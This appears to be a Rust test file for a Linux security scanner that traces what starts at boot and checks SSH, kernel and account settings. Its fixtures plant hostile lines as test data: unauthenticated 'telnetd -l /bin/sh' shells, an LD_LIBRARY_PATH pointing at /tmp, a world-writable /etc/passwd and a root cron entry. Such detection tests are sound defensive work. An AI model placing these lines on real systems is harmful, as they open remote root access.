fn a_library_path_in_a_file_that_a_profile_reads_in_is_found() {
    const NEW: &str = "/etc/profile.d/zz-new.sh";
    for loops in [
        "for script in /etc/profile.d/*.sh ; do\n\tif [ -r \"$script\" ] ; then\n\t\t. \"$script\"\n\tfi\ndone\nunset script\n",
        "if [ -d /etc/profile.d ]; then\n for i in /etc/profile.d/*.sh; do\n  if [ -r $i ]; then\n   . $i\n  fi\n done\n unset i\nfi\n",
        "for i in /etc/profile.d/*.sh /etc/profile.d/sh.local ; do\n if [ -r \"$i\" ]; then\n  if [ \"${-#*i}\" != \"$-\" ]; then\n   . \"$i\"\n  else\n   . \"$i\" >/dev/null\n  fi\n fi\ndone\n",
        "[ -d /etc/profile.d ] && for FILE in /etc/profile.d/*.sh; do\n [ -e \"$FILE\" ] && . \"$FILE\"\ndone\nunset FILE\n",
        "for i in $(run-parts --list --regex '^[a-zA-Z0-9_][a-zA-Z0-9._-]*\\.sh$' /etc/profile.d); do\n if [ -r $i ]; then\n  . $i\n fi\ndone\nunset i\n",
        "for i in $(run-parts --list /etc/profile.d); do . $i; done\n",
    ] {
        let little = ways::systemd();
        little
            .file("/usr/bin/run-parts", 0o755, linked().bytes())
            .file("/etc/profile", 0o644, loops)
            .file("/etc/profile.d/a.sh", 0o644, "export A=b\n")
            .file(NEW, 0o644, "export LD_LIBRARY_PATH=/tmp/x:$LD_LIBRARY_PATH\n");
        let found = answers(&little, "library-paths-safe");
        let names = |one: &String| one.starts_with(NEW) && one.contains("/tmp/x");
        assert!(found.iter().any(names), "{loops}: {found:?}");
    }
}

/// What the firmware hands to the start is locked: the rules it can matter to
/// name the file and have no answer, and the others keep theirs.
#[test]
fn what_is_locked_and_for_the_start_is_named_where_it_can_matter() {
    const ALL: &[&str] = &[SETTINGS, FSTAB, MOUNTED, ROOT, EMPTY];
    const SETTINGS: &str = "kernel-runtime-settings";
    const FSTAB: &str = "fstab-points-at-this-disk";
    const MOUNTED: &str = "mounts-restricted";
    const ROOT: &str = "one-root-account";
    const EMPTY: &str = "no-empty-password";
    let little = || {
        let little = ways::systemd();
        little
            .file(
                "/boot/vmlinuz-6.12.1",
                0o644,
                crate::facts::kernel::make("6.12.1"),
            )
            .file(
                "/etc/fstab",
                0o644,
                "tmpfs /srv/x tmpfs nosuid,nodev,noexec 0 0\n",
            );
        little
    };
    let open = |little: &Little, path: &str| -> Vec<&str> {
        let rules = little.look(None);
        let open = ALL.iter().filter(|rule| {
            let rule = of(&rules, rule);
            let says = rule.note.as_deref().is_some_and(|note| note.contains(path));
            says && rule.outcome != Outcome::Pass
        });
        open.copied().collect()
    };
    for (name, wanted) in [
        ("sysctl.extra", &[SETTINGS][..]),
        ("fstab.extra", &[FSTAB, MOUNTED]),
        ("sysusers.extra", &[ROOT, EMPTY]),
        ("tmpfiles.extra", &[SETTINGS, ROOT, EMPTY]),
        ("userdb.user.ann", &[ROOT, EMPTY]),
        ("systemd.extra-unit.x.service", ALL),
        ("systemd.unit-dropin.cron.service", ALL),
        ("udev.rules.50-x", ALL),
        ("firstboot.locale", &[]),
        ("own", &[]),
    ] {
        for place in ["/boot/loader/credentials", "/efi/EFI/Linux/a.efi.extra.d"] {
            let path = format!("{place}/{name}.cred");
            let little = little();
            assert_eq!(open(&little, &path), [""; 0], "{path}");
            little.file(&path, 0o600, "x");
            assert_eq!(open(&little, &path), wanted, "{path}");
        }
    }
    // One that can be read is no secret: what it says counts.
    let little = little();
    ways::enabled(&little, "ExecStart=/bin/true\nImportCredential=sysctl.*");
    let redirects = "net.ipv4.conf.all.accept_redirects=1\n";
    little.file("/etc/credstore/sysctl.extra", 0o600, redirects);
    assert_eq!(open(&little, "/etc/credstore/sysctl.extra"), [""; 0]);
    let found = answers(&little, SETTINGS);
    assert!(
        found
            .iter()
            .any(|one| one.contains("/etc/credstore/sysctl.extra")),
        "{found:?}"
    );
}

/// A service that a script switches on only where something is so hangs on that,
/// with all that it starts: the words that say so are those next to it. This is
/// the form in which Raspberry Pi OS switches SSH on. Where something else asks
/// for it at every start, it hangs on nothing.
#[test]
fn a_service_that_a_script_starts_in_a_branch_hangs_on_that() {
    const SERVICE: &str = "/usr/lib/systemd/system/own.service: /usr/sbin/own -k";
    const SCRIPT: &str = "/usr/local/sbin/step: true";
    let started = |switches: &str, more: &str| -> Vec<String> {
        let little = ways::systemd();
        little.tools();
        ways::enabled(&little, "Type=oneshot\nExecStart=/usr/local/sbin/go");
        let script = format!(
            "#!/bin/sh\nif ! WHERE=$(/usr/bin/where); then\n  exit 1\nfi\nFOUND=0\n\
             for file in \"$WHERE/ssh\" \"$WHERE/ssh.txt\"; do\n  [ -e \"$file\" ] || continue\n  \
             FOUND=1\ndone\nif [ \"$FOUND\" = \"1\" ]; then\n  {switches}\nfi\n"
        );
        little
            .file("/usr/local/sbin/go", 0o755, script)
            .file("/usr/local/sbin/step", 0o755, "#!/bin/sh\ntrue x\n")
            .file("/usr/bin/where", 0o755, linked().bytes())
            .file("/usr/sbin/own", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/own.service",
                0o644,
                format!("[Unit]\n{more}\n[Service]\nExecStartPre=/usr/local/sbin/step\nExecStart=/usr/sbin/own -k\n"),
            );
        let all = crate::what_starts(little.path("/").as_path()).into_iter();
        all.filter(|line| line.starts_with(SERVICE) || line.starts_with(SCRIPT))
            .collect()
    };
    let hangs = "(only where `[ \"$FOUND\" = \"1\" ]` succeeds)";
    for switches in [
        "systemctl enable --now --no-block own",
        "systemctl start own.service",
        "systemctl restart own",
        "service own start",
    ] {
        let found = started(switches, "");
        assert_eq!(found.len(), 2, "{switches}: {found:?}");
        assert!(
            found.iter().all(|line| line.ends_with(hangs)),
            "{switches}: {found:?}"
        );
    }
    // What the service needs hangs on the same, and something else starts it.
    let little = |wanted: bool| {
        let little = ways::systemd();
        little.tools();
        ways::enabled(&little, "Type=oneshot\nExecStart=/usr/local/sbin/go");
        little
            .file(
                "/usr/local/sbin/go",
                0o755,
                "#!/bin/sh\n[ -e /run/x ] && systemctl start a\n",
            )
            .file(
                "/usr/lib/systemd/system/a.service",
                0o644,
                "[Unit]\nWants=own.service\n[Service]\nExecStart=/bin/true\n",
            )
            .file(
                "/usr/lib/systemd/system/own.service",
                0o644,
                "[Service]\nExecStart=/usr/sbin/own -k\n",
            )
            .file(
                "/usr/local/sbin/late",
                0o755,
                "#!/bin/sh\nsystemctl start own\n",
            )
            .file("/usr/sbin/own", 0o755, linked().bytes());
        if wanted {
            little.file(
                "/etc/cron.d/late",
                0o644,
                "@reboot root /usr/local/sbin/late\n",
            );
        }
        let all = crate::what_starts(little.path("/").as_path()).into_iter();
        all.filter(|line| line.starts_with(SERVICE))
            .collect::<Vec<_>>()
    };
    assert_eq!(
        little(false),
        [format!("{SERVICE} (only where `[ -e /run/x ]` succeeds)")]
    );
    assert!(
        little(true).contains(&SERVICE.to_string()),
        "{:?}",
        little(true)
    );
}

/// `run-parts` starts what may be started, and leaves out all else.
#[test]
fn of_a_directory_only_what_may_be_started_is() {
    let little = starting(
        "/usr/local/sbin/go",
        b"#!/bin/sh\ncd /usr/share\nrun-parts own\n",
    );
    for (mode, wanted) in [(0o644, "pass"), (0o755, "fail")] {
        little.file("/usr/share/own/x", mode, "#!/bin/sh\ntelnetd -l /bin/sh\n");
        let found = answers(&little, REMOTE);
        assert_eq!(found.last().unwrap(), wanted, "{mode:o}: {found:?}");
    }
}

/// With `--list` it only says which there are, by a pattern if it is given one,
/// and a shell reads them: they need not be ones that may be started.
#[test]
fn of_what_is_listed_for_a_shell_only_the_names_count() {
    for (says, wanted) in [
        ("--list /usr/share/own", "fail"),
        ("--list --regex '^[a-z]*\\.sh$' /usr/share/own", "fail"),
        ("--regex='\\.sh$' --list /usr/share/own", "fail"),
        ("--list --regex '\\.csh$' /usr/share/own", "pass"),
    ] {
        let script = format!("#!/bin/sh\nfor x in $(run-parts {says}); do . $x; done\n");
        let little = starting("/usr/local/sbin/go", script.as_bytes());
        little.file("/usr/share/own/x.sh", 0o644, "telnetd -l /bin/sh\n");
        let found = answers(&little, REMOTE);
        assert_eq!(found.last().unwrap(), wanted, "{says}: {found:?}");
    }
}

/// A user, or whoever writes into the journal, can have the name of a program:
/// what is started stands behind that.
#[test]
fn the_name_of_a_user_is_not_the_program() {
    for line in [
        "runuser -u git -- /usr/local/sbin/go",
        "runuser -u git /usr/local/sbin/go x",
        "sudo -n -u git -g git /usr/local/sbin/go",
        "su git /usr/local/sbin/go",
        "exec -a git /usr/local/sbin/go",
        "gosu git /usr/local/sbin/go",
        "s6-setuidgid git nice -n 5 /usr/local/sbin/go",
        "chpst -b git -u git /usr/local/sbin/go",
        "systemd-cat -t git -p err /usr/local/sbin/go",
        "systemd-run --unit git /usr/local/sbin/go",
        "start-stop-daemon --start --name git --chuid git --exec /usr/local/sbin/go",
        "start-stop-daemon -S -n git -c git -x /usr/local/sbin/go",
        // These have no name behind that letter.
        "nsenter -t 1 -m -u /usr/local/sbin/go",
        "unshare -u /usr/local/sbin/go",
    ] {
        let little = starting(
            "/usr/local/sbin/start-it",
            format!("#!/bin/sh\n{line}\n").as_bytes(),
        );
        little
            .file(
                "/usr/local/sbin/go",
                0o755,
                "#!/bin/sh\ntelnetd -l /bin/sh\n",
            )
            .file("/usr/bin/git", 0o755, linked().bytes());
        let found = answers(&little, REMOTE);
        assert!(
            found[0].starts_with("/usr/local/sbin/go: telnetd"),
            "{line}: {found:?}"
        );
    }
}

/// procd puts a service with a jail behind a program of its own, where that is
/// on the disk: this one runs then, too, and with the rights of root.
#[test]
fn an_instance_of_procd_with_a_jail_is_started_by_way_of_ujail() {
    let started = |jail: &str, has_ujail: bool| -> Vec<String> {
        let little = ways::with_first("procd");
        little
            .file(
                "/etc/init.d/x",
                0o755,
                format!(
                    "#!/bin/sh /etc/rc.common\nSTART=50\nstart_service() {{\n\
                     \tprocd_open_instance\n\tprocd_set_param command /usr/sbin/own -k\n\
                     \t{jail}\n\tprocd_set_param respawn\n\tprocd_close_instance\n}}\n"
                ),
            )
            .link("/etc/rc.d/S50x", "../init.d/x")
            .file("/usr/sbin/own", 0o755, linked().bytes());
        if has_ujail {
            little.file("/sbin/ujail", 0o755, linked().bytes());
        }
        let all = crate::what_starts(little.path("/").as_path()).into_iter();
        all.filter(|line| line.contains("/sbin/ujail")).collect()
    };
    let jail = "procd_add_jail own ubus log";
    let line = "/etc/init.d/x: /sbin/ujail -n own -- /usr/sbin/own -k";
    assert_eq!(started(jail, true), [line]);
    let asks = |file: &str| format!("[ -x /sbin/ujail -a -e {file} ] && {jail}");
    assert_eq!(started(&asks("/etc/rc.d/S50x"), true), [line]);
    assert!(started(&asks("/etc/capabilities/own.json"), true).is_empty());
    let found = started(&asks("/run/own.json"), true);
    let is_one = |one: &String| one.starts_with(line) && one.contains("only where");
    assert!(found.iter().any(is_one), "{found:?}");
    assert_eq!(started(jail, false), [""; 0]);
    assert!(started("true", true).is_empty());
}

/// Which program a script of OpenRC names can hang on branches: each of them is
/// one that may be started, also the one where no branch is taken. This is the
/// form of Alpine's script for the SSH server.
#[test]
fn every_program_that_a_script_of_openrc_may_name_is_told() {
    let little = ways::with_first("openrc-init");
    little
        .file(
            "/etc/init.d/x",
            0o755,
            "#!/sbin/openrc-run\ncommand=\"${OWN:-\"/usr/sbin/plain\"}\"\ncommand_args=\"-f x\"\n\
             asks() {\n\t\"$command\" -G 2>/dev/null | grep -iqxE -e \"$1\"\n}\n\
             if [ -x /run/own/one ] && command=\"/run/own/one\" \\\n\
             \t\tasks \"(A|B)c yes\"; then\n\tcommand=\"${OWN:-\"/run/own/one\"}\"\n\
             elif [ -x /run/own/two ] && command=/run/own/two asks \"D yes\"; then\n\
             \tcommand=/run/own/two\nfi\n",
        )
        .link("/etc/runlevels/default/x", "/etc/init.d/x")
        .file("/usr/sbin/plain", 0o755, linked().bytes());
    let all = crate::what_starts(little.path("/").as_path());
    for program in ["/usr/sbin/plain", "/run/own/one", "/run/own/two"] {
        let line = format!("/etc/init.d/x: {program} -f x");
        assert!(
            all.iter().any(|one| one.starts_with(&line)),
            "{line}: {all:#?}"
        );
    }
    // Files that are nowhere, and that nobody makes, are in no branch.
    let bytes = std::fs::read_to_string(little.path("/etc/init.d/x")).unwrap();
    little.file(
        "/etc/init.d/x",
        0o755,
        bytes.replace("/run/own/", "/usr/own/"),
    );
    let all = crate::what_starts(little.path("/").as_path());
    let own: Vec<&String> = all.iter().filter(|one| one.contains(" -f x")).collect();
    assert_eq!(own, ["/etc/init.d/x: /usr/sbin/plain -f x"]);
}

/// Alpine's script for the SSH server starts it each time, and tells it more
/// where a name is another; what it does when it is told to `reload` comes too
/// late to say anything of that.
#[test]
fn a_service_of_openrc_that_is_not_told_the_same_each_time_is_started_each_time() {
    let little = ways::with_first("openrc-init");
    little
        .file("/usr/sbin/sshd", 0o755, server("9.9p1"))
        .file("/etc/ssh/sshd_config", 0o600, "StrictModes no\n")
        .file(
            "/etc/init.d/sshd",
            0o755,
            "#!/sbin/openrc-run\ncommand=/usr/sbin/sshd\npidfile=\"${OWN:-/run/a.pid}\"\n\
             checkconfig() {\n\t[ \"$pidfile\" != /run/a.pid ] \\\n\t\t&& \
             command_args=\"$command_args -o PidFile=$pidfile\"\n\
             \t\"$command\" -t $command_args || return 1\n}\nstart_pre() {\n\tcheckconfig\n}\n\
             reload() {\n\tcheckconfig\n}\n",
        )
        .link("/etc/runlevels/default/sshd", "/etc/init.d/sshd");
    let rules = little.look(None);
    let rule = of(&rules, "ssh-server-settings");
    let one = rule.findings.iter().find(|one| one.what == "StrictModes");
    let why = &one.unwrap().why;
    assert!(why.ends_with(").") && !why.contains("only"), "{why}");
    let all = crate::what_starts(little.path("/").as_path());
    let starts = |line: &&String| {
        let its = line.strip_prefix("/etc/init.d/sshd: /usr/sbin/sshd");
        its.is_some_and(|words| !words.starts_with(" -t"))
    };
    let own: Vec<&str> = all.iter().filter(starts).map(String::as_str).collect();
    let lines = [
        "/etc/init.d/sshd: /usr/sbin/sshd",
        "/etc/init.d/sshd: /usr/sbin/sshd $command_args -o PidFile=/run/a.pid",
    ];
    assert!(
        own.len() == 2 && lines.iter().all(|line| own.contains(line)),
        "{own:#?}"
    );
}

/// A script is read with the word that the start gives it, however long it is
/// and whatever else it is told at other times: what it does for a word that it
/// never gets is not done.
#[test]
fn a_long_script_does_what_the_start_tells_it() {
    let script = |start: &str| {
        let long = "# There is more to say of this than there is room for here.\n".repeat(6000);
        let writes = "echo \"* * * * * root $(cat /run/x)\" > /etc/cron.d/x";
        format!(
            "#!/bin/sh\n{long}main() {{\n case \"$1\" in\n start) {start} ;;\n reload) sync ;;\n \
             stop) sync ;;\n set-up) {writes} ;;\n esac\n}}\n( main \"$@\" )\n"
        )
    };
    let little = |start: &str| {
        let little = ways::systemd();
        let go = "/usr/local/sbin/go";
        ways::enabled(
            &little,
            &format!("ExecStart={go} start\nExecReload={go} reload\nExecStop={go} stop"),
        );
        little.file(go, 0o755, script(start)).file(
            "/usr/lib/udev/rules.d/x.rules",
            0o644,
            format!("RUN+=\"{go} reload\"\n"),
        );
        little
    };
    let one = little("true");
    assert_eq!(answers(&one, REMOTE), ["pass"], "{:#?}", one.limits());
    // It does it at the start, or for a word that only the running system knows.
    for start in ["go set-up", "main set-up", "main \"$(cat /run/x)\""] {
        assert_eq!(answers(&little(start), REMOTE), ["not_answered"], "{start}");
    }
}

fn answers(little: &Little, rule: &str) -> Vec<String> {
    let rules = little.look(None);
    let rule = of(&rules, rule);
    let found = rule
        .findings
        .iter()
        .map(|one| format!("{}: {}", one.what, one.why));
    found.chain([rule.outcome.as_str().to_string()]).collect()
}

/// A script that writes units may ask for a word on the kernel's line that keeps
/// it from doing so: without the word it does. Another one waits for its word.
/// Which words the kernel is told stands in the boot loader's files, so what a
/// script asks about them has an answer.
#[test]
fn what_a_generator_asks_of_the_kernels_words_has_an_answer() {
    let is_started = |body: &str, words: &str| {
        let little = with_systemd();
        little.tools();
        little
            .file(
                "/boot/loader/entries/a.conf",
                0o644,
                format!("title A\nlinux /vmlinuz\noptions root=LABEL=x {words}\n"),
            )
            .file(
                "/usr/lib/systemd/system-generators/own",
                0o755,
                format!("#!/bin/sh\n{body}\n"),
            )
            .file("/usr/lib/systemd/system/own.target", 0o644, "[Unit]\n")
            .file(
                "/usr/lib/systemd/system/own.service",
                0o644,
                "[Service]\nExecStart=/usr/sbin/telnetd -F -l /bin/sh\n",
            )
            .link(
                "/etc/systemd/system/own.target.wants/own.service",
                "/usr/lib/systemd/system/own.service",
            )
            .link("/usr/sbin/telnetd", "/bin/busybox");
        let startup = crate::facts::startup::Startup::read(&little.tree);
        startup.units.found.contains_key(&b"own.service"[..])
    };
    const LINK: &str =
        "ln -snf /usr/lib/systemd/system/own.target \"$2/multi-user.target.wants/own.target\"";
    let ways = |asks: &str| -> Vec<String> {
        [
            "grep -q own=yes /proc/cmdline && LINK",
            "grep -q own=yes < /proc/cmdline && LINK",
            "cat /proc/cmdline | grep -q own=yes && LINK",
            "grep -qE '(^| )own=yes( |$)' /proc/cmdline && LINK",
            "[ -n \"$(grep own=yes /proc/cmdline)\" ] && LINK",
            "read line < /proc/cmdline\ncase \" $line \" in *\" own=yes \"*) LINK;; esac",
            "line=$(cat /proc/cmdline)\ncase \" $line \" in *\" own=yes \"*) LINK;; esac",
            "line=$(< /proc/cmdline)\ncase \" $line \" in *\" own=yes \"*) LINK;; esac",
            "[ -r /proc/cmdline ] && read line < /proc/cmdline\ncase \"$line\" in *own=yes*) LINK;; esac",
            "for word in $(cat /proc/cmdline); do case $word in own=yes) LINK;; esac; done",
            "for word in $(cat /proc/cmdline); do [ \"$word\" = own=yes ] && go=1; done\n\
             [ -n \"$go\" ] && LINK",
            "go=no\nread line < /proc/cmdline\nfor word in $line; do case $word in own=yes) go=yes;; \
             esac; done\nif [ $go = yes ]; then LINK; fi",
            "read -r line < /proc/cmdline\n[ \"${line#*own=yes}\" != \"$line\" ] && LINK",
            "grep -q own=yes /proc/cmdline || exit 0\nLINK",
            "read line < /proc/cmdline\ncase \"$line\" in *own=yes*) ;; *) exit 0;; esac\nLINK",
            "want() { read line < /proc/cmdline; case \"$line\" in *own=yes*) return 0;; esac; \
             return 1; }\nif want; then LINK; fi",
            // Nobody follows these: what waits for a word does nothing without it.
            "sed 's/ /\\n/g' /proc/cmdline | grep -qx own=yes && LINK",
            "awk '/own=yes/ { found = 1 } END { exit !found }' /proc/cmdline && LINK",
            "while read line; do case \"$line\" in *own=yes*) LINK;; esac; done < /proc/cmdline",
        ]
        .map(|way| way.replace("LINK", asks))
        .to_vec()
    };
    for way in ways(LINK) {
        assert!(!is_started(&way, "quiet"), "{way}");
        assert!(is_started(&way, "own=yes quiet"), "{way}");
    }
    for way in [
        "grep -q own=no /proc/cmdline && exit 0\nLINK",
        "if ! grep -q own=no /proc/cmdline; then LINK; fi",
        "if grep -q own=no /proc/cmdline; then :; else LINK; fi",
        "for word in $(cat /proc/cmdline); do [ \"$word\" = own=no ] && exit 0; done\nLINK",
        "read line < /proc/cmdline\ncase \" $line \" in *\" own=no \"*) exit 0;; esac\nLINK",
        "read line < /proc/cmdline\ncase \" $line \" in *\" own=no \"*) ;; *) LINK;; esac",
        "go=yes\nread line < /proc/cmdline\nfor word in $line; do case $word in own=no) go=no;; esac; \
         done\nif [ $go = yes ]; then LINK; fi",
        "stop() { read line < /proc/cmdline; case \"$line\" in *own=no*) return 0;; esac; return 1; \
         }\nif stop; then exit 0; fi\nLINK",
        // cloud-init's, as it was up to its release 23: whether it does goes by
        // more than the word.
        "result=on\nread line < /proc/cmdline\nword=${line##* own=}\n[ \"$word\" = no ] && \
         result=off\nif [ $result = on ]; then\n [ -e \"$2/x\" ] || LINK\nfi",
    ] {
        let way = way.replace("LINK", LINK);
        assert!(is_started(&way, "quiet"), "{way}");
    }
}

/// A function that says yes in one place and no at its end says one of both, and
/// not what stands last.
#[test]
fn a_function_that_returns_in_two_places_says_one_of_both() {
    let started = |body: &str| {
        let little = with_systemd();
        little.tools();
        little
            .file(
                "/usr/lib/systemd/system/own.service",
                0o644,
                "[Service]\nExecStart=/usr/bin/own\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/own.service",
                "/usr/lib/systemd/system/own.service",
            )
            .file("/usr/bin/own", 0o755, format!("#!/bin/sh\n{body}\n"))
            .link("/usr/sbin/telnetd", "/bin/busybox");
        let startup = crate::facts::startup::Startup::read(&little.tree);
        let is_it = |one: &&crate::facts::startup::Started| {
            let own = one.words.first();
            own.is_some_and(|own| own.ends_with(b"telnetd"))
        };
        let only = |one: &crate::facts::startup::Started| {
            one.only.as_deref().unwrap_or("each time").to_string()
        };
        let all: Vec<String> = startup.started.iter().filter(is_it).map(only).collect();
        all.join("; ")
    };
    const DO: &str = "telnetd -l /bin/sh";
    for asks in [
        "[ -e /run/x ] && return 0\n return 1",
        "read v < /run/x\n case \"$v\" in yes) return 0;; esac\n return 1",
        "case \"$(cat /run/x)\" in yes) return 0;; *) return 1;; esac",
        "if grep -q yes /run/x; then return 0; fi\n return 1",
        "while read v; do [ \"$v\" = yes ] && return 0; done < /run/x\n return 1",
        "for v in $(cat /run/x); do [ \"$v\" = yes ] && return 0; done\n return 1",
        "inner() { [ -e /run/x ] && return 0; return 1; }\n inner",
    ] {
        for then in [
            format!("if want; then {DO}; fi"),
            format!("want && {DO}"),
            format!("want || exit 0\n{DO}"),
        ] {
            let body = format!("want() {{\n {asks}\n}}\n{then}");
            assert_eq!(started(&body), "only where `want` succeeds", "{body}");
        }
    }
    // The same in both places.
    let body = format!("want() {{\n [ -e /run/x ] && return 0\n return 0\n}}\nwant && {DO}");
    assert_eq!(started(&body), "each time");
    let body = format!("want() {{\n [ -e /run/x ] && return 1\n return 1\n}}\nwant && {DO}");
    assert_eq!(started(&body), "");
    // What was said before the function was called is of no account.
    let body = format!(
        "want() {{\n [ -e /run/x ] && return 0\n return 1\n}}\nwont() {{ return 1; }}\nwant\nwont || {DO}"
    );
    assert_eq!(started(&body), "each time");
}

/// openEuler's first start goes through a list of settings, and which file each
/// is for stands there: nothing is said for sure of a file that such a list
/// names, and nothing at all of a setting in it.
#[test]
fn what_a_script_changes_by_a_list_is_not_taken_for_what_is_there() {
    const HARDENS: &str = "#!/bin/bash\n\
        while getopts c: arg \"$@\"; do case $arg in c) list=$OPTARG ;; esac; done\n\
        grep -v '^#' $list | while read line; do\n\
        file=$(echo \"$line\" | cut -d@ -f3)\n\
        sed -i \"\\$a $(echo \"$line\" | cut -d@ -f4-)\" $file\ndone\n";
    const LIST: &str = "# not /etc/hosts\n1@m@/etc/ssh/sshd_config@StrictModes yes\n\
        2@m@/etc/sysctl.conf@net.ipv4.conf.all.accept_redirects@=0\n";
    let system = |script: &str, called: &str| {
        let little = with_ssh("StrictModes no\n");
        let start = "/etc/init.d/rcS";
        let before = std::fs::read_to_string(little.path(start)).unwrap();
        little
            .file(start, 0o755, format!("{before}{called}\n/usr/sbin/sshd\n"))
            .file("/usr/sbin/harden", 0o755, script)
            .file("/etc/harden.conf", 0o644, LIST)
            .file("/etc/sysctl.conf", 0o644, "# nothing\n")
            .file("/etc/hosts", 0o644, "")
            .file(
                "/boot/vmlinuz-6.12.1",
                0o644,
                crate::facts::kernel::make("6.12.1"),
            )
            .tools();
        little
    };
    let says = "`/usr/sbin/harden` changes files when the system starts by the list in \
                `/etc/harden.conf`, and that was not followed; it names `/etc/ssh/sshd_config` \
                and `/etc/sysctl.conf`.";
    let of_ssh = |little: &Little| {
        let rules = little.look(None);
        let rule = of(&rules, "ssh-server-settings");
        let one = rule.findings.iter().find(|one| one.what == "StrictModes");
        one.unwrap().why.clone()
    };
    let redirects = |little: &Little| {
        let rule = "kernel-runtime-settings";
        with(little, rule).contains(&"net.ipv4.conf.all.accept_redirects".to_string())
    };
    let called = "/usr/sbin/harden -c /etc/harden.conf";
    let little = system(HARDENS, called);
    assert!(
        little.limits().contains(&says.to_string()),
        "{:?}",
        little.limits()
    );
    assert!(of_ssh(&little).ends_with(
        "`/usr/sbin/harden` changes that file at the start, by a list that was not followed."
    ));
    assert!(!redirects(&little));
    // What no file sets yet, and only the list names, has no answer. That a line
    // is there already, or that the list is about something else, is one.
    let list = format!(
        "{LIST}3@m@/etc/ssh/sshd_config@MACs @hmac-sha2-512\n\
         4@m@/etc/ssh/sshd_config@AllowTcpForwarding @no\n\
         5@m@/etc/hosts@MaxAuthTries @3\n6@m@/etc/sysctl.conf@kernel.dmesg_restrict=@1\n"
    );
    little.file("/etc/harden.conf", 0o644, list).file(
        "/boot/config-6.12.1",
        0o644,
        "CONFIG_A=y\n# CONFIG_SECURITY_DMESG_RESTRICT is not set\n",
    );
    let fared = |little: &Little, rule: &str, row: &str| {
        let rules = little.look(None);
        let rule = of(&rules, rule);
        let fails = rule.findings.iter().any(|one| one.what == row);
        let open = rule.unanswered.iter().any(|one| one == row);
        assert!(!(fails && open), "{row}");
        let note = rule.note.clone().unwrap_or_default();
        let by_the_list = "Nothing but the list in `/etc/harden.conf`, by which \
                           `/usr/sbin/harden` changes files at the start, decides about ";
        let is_said = note.split(by_the_list).skip(1).any(|rest| {
            let these = rest.split(';').next().unwrap_or_default();
            these.contains(&format!("`{row}`"))
        });
        assert_eq!(open, is_said, "{row}: {note}");
        (fails, open)
    };
    let (ssh, kernel) = ("ssh-server-settings", "kernel-settings");
    for (rule, row, wanted) in [
        (ssh, "MACs", (false, true)),
        (ssh, "DisableForwarding", (false, true)),
        (ssh, "MaxAuthTries", (true, false)),
        (ssh, "StrictModes", (true, false)),
        (kernel, "CONFIG_SECURITY_DMESG_RESTRICT", (false, true)),
    ] {
        assert_eq!(fared(&little, rule, row), wanted, "{row}");
    }
    little
        .file(
            "/etc/ssh/sshd_config",
            0o600,
            "MACs hmac-md5\nPermitTunnel yes\n",
        )
        .file("/etc/sysctl.conf", 0o644, "kernel.dmesg_restrict=0\n");
    for (rule, row) in [
        (ssh, "MACs"),
        (ssh, "DisableForwarding"),
        (kernel, "CONFIG_SECURITY_DMESG_RESTRICT"),
    ] {
        assert_eq!(fared(&little, rule, row), (true, false), "{row}");
    }
    // It only reads the list, it changes one file whose name it has, and nobody
    // starts it.
    for (script, called) in [
        ("#!/bin/sh\ngrep -v '^#' $2\n", called),
        ("#!/bin/sh\ngrep -v '^#' $2\necho x >> /etc/motd\n", called),
        (HARDENS, "true"),
    ] {
        let little = system(script, called);
        assert!(
            !little.limits().join(" ").contains("by the list"),
            "{script}"
        );
        assert!(!of_ssh(&little).contains("by a list"), "{script}");
        assert!(redirects(&little), "{script}");
    }
}

/// Dracut looks for each of its parts by a pattern, in a directory with some
/// hundred of them, and a system may start it in many ways.
#[test]
fn a_script_may_look_through_a_directory_for_each_of_many_names() {
    let little = good();
    let start = "/etc/init.d/rcS";
    let before = std::fs::read_to_string(little.path(start)).unwrap();
    for number in 0..200 {
        little.file(&format!("/usr/lib/parts/{number:03}part"), 0o644, "");
    }
    let lines: String = (0..700)
        .map(|number| format!("for x in /usr/lib/parts/???own-{number}; do sync; done\n"))
        .collect();
    little
        .file(
            start,
            0o755,
            format!("{before}{lines}chmod 0666 /etc/passwd\n"),
        )
        .tools();
    let rules = little.look(None);
    let limits = little.limits().join(" ");
    assert!(!limits.contains("oo many files"), "{limits}");
    let found = &of(&rules, "account-files-protected").findings;
    assert!(
        found
            .iter()
            .any(|one| one.what == "/etc/init.d/rcS: /etc/passwd"),
        "{found:#?}"
    );
}
